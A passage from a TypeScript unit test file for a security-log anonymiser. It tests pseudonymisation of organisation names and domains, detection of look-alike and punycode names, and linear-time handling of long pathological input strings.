      'term-aa11bb-form-0d',
    ])
    expect(pseudonymShaped('x'.repeat(40_000) + ' user-' + 'a'.repeat(40_000))).toEqual([])
  })

  it('leaves in clear the words said to be no names, inside the organisation domains excepted', async () => {
    const { a } = await learnt({ keep: ['Corp', 'beta'] })
    expect(a.text('BETA site')).toBe('BETA site')
    expect(a.text('vpn.beta-industries.com')).toMatch(/^vpn\.org-[0-9a-f]{6}-org-[0-9a-f]{6}\.com$/)
    a.setKeep([])
    a.learn('events', { targetDomain: 'BETA' })
    expect(a.text('BETA site')).toMatch(/^ORG-[0-9A-F]{6} site$/)
  })
})

describe('names that imitate', () => {
  it('reads look-alike characters as the letters they imitate', () => {
    expect(skeleton('acrne')).toBe(skeleton('acme'))
    expect(skeleton('аcme')).toBe(skeleton('acme'))
    expect(skeleton('paypa1')).toBe(skeleton('paypal'))
    expect(skeleton('rnicrosoft')).toBe(skeleton('microsoft'))
    expect(punycodeToUnicode('xn--mnchen-3ya')).toBe('münchen')
    expect(punycodeToUnicode('xn--cme-corp-06g')).toBe('аcme-corp')
    expect(punycodeToUnicode('plain')).toBe('plain')
    expect(editDistance('dupont', 'dupotn', 1)).toBe(1)
    expect(editDistance('dupont', 'martin', 2)).toBe(3)
  })

  it('takes one slip for an imitation only from five letters, and never the name itself', () => {
    const org = orgNames(['acme', 'contoso', 'northwindtraders'])
    expect(resembles('acme', org)).toBeNull()
    expect(resembles('acne', org)).toBeNull()
    expect(resembles('acrne', org)).toBe('acme')
    expect(resembles('contosso', org)).toBe('contoso')
    expect(resembles('comtoso', org)).toBe('contoso')
    expect(resembles('northwindtradres', org)).toBe('northwindtraders')
    expect(resembles('nortwindtradrs', org)).toBe('northwindtraders')
    expect(resembles('fabrikam', org)).toBeNull()
  })
})

describe('hostile text', () => {
  // the scanner is built at run time from the names a case holds (test/regexTiming.test.ts lists it as timed here)
  const N = 100_000
  const runs = [
    'a'.repeat(N),
    'a.'.repeat(N / 2),
    'a-'.repeat(N / 2),
    'a@'.repeat(N / 2),
    'a.b@'.repeat(N / 4),
    '1.'.repeat(N / 2),
    '1.1.1.'.repeat(N / 6),
    ':'.repeat(N),
    'a:'.repeat(N / 2),
    '1:'.repeat(N / 2),
    'ab:'.repeat(N / 3),
    'S-1-5-21-' + '1-'.repeat(N / 2),
    '\\\\'.repeat(N / 2),
    'ws-0042.'.repeat(N / 8),
    'x.acme.'.repeat(N / 7),
    'acme[.]'.repeat(N / 7),
    'CN=a,'.repeat(N / 5),
    'DC=a,'.repeat(N / 5),
    '/Users/'.repeat(N / 7),
    'jdupont'.repeat(N / 7),
    'Jean Dupont '.repeat(N / 12),
    '00:1a:'.repeat(N / 6),
    '{6f1e3a2b-'.repeat(N / 10),
    '+33 1 '.repeat(N / 6),
    '01 23 '.repeat(N / 6),
    '+1.'.repeat(N / 3),
    'FR76 3000 '.repeat(N / 10),
    'fr76'.repeat(N / 4),
    'acme'.repeat(N / 4),
    'xacme'.repeat(N / 5),
    'jdupont2'.repeat(N / 8),
    'user-abcdef--'.repeat(N / 13),
    '-'.repeat(N),
    'QUJD'.repeat(N / 4),
    'a%40'.repeat(N / 4),
    'www.acrne.'.repeat(N / 10),
    'xn--'.repeat(N / 4),
  ]
  it.each(runs.map((r) => [r.slice(0, 12), r]))('rewrites %s… in linear time', async (_, run) => {
    const p = await Pseudonymizer.create(new Uint8Array(32))
    const a = new Anonymizer(p, { external: true, terms: ['acme'] })
    a.learn('case', { settings: { internalDomains: ['acme.local'] } })
    a.learn('events', { computer: 'WS-0042.acme.local', targetUser: 'jdupont', displayName: 'Jean Dupont', tenantId: '6f1e3a2b-0c4d-4e5f-8a9b-0c1d2e3f4a5b', fromDomain: 'evil.example' })
    a.learn('findings', { ruleId: 'win-x' })
    let t = performance.now()
    a.learn('events', { message: run })
    a.finish()
    expect(performance.now() - t).toBeLessThan(400)
    t = performance.now()
    a.text(run)
    expect(performance.now() - t).toBeLessThan(400)
    t = performance.now()
    a.leftovers(run, true)
    expect(performance.now() - t).toBeLessThan(400)
    t = performance.now()
    reidentify(run, { entries: [{ type: 'user', original: 'x', pseudonym: 'user-abcdef' }] })
    expect(performance.now() - t).toBeLessThan(400)
    // with the key at hand, addresses and SIDs are computed back as well
    const r = new Reidentifier(p.used.values(), p)
    t = performance.now()
    r.text(run)
    expect(performance.now() - t).toBeLessThan(400)
    const s = new StreamReidentifier(r)
    t = performance.now()
    for (let i = 0; i < run.length; i += 20_000) s.push(run.slice(i, i + 20_000))
    s.flush()
    expect(performance.now() - t).toBeLessThan(400)
  })
})
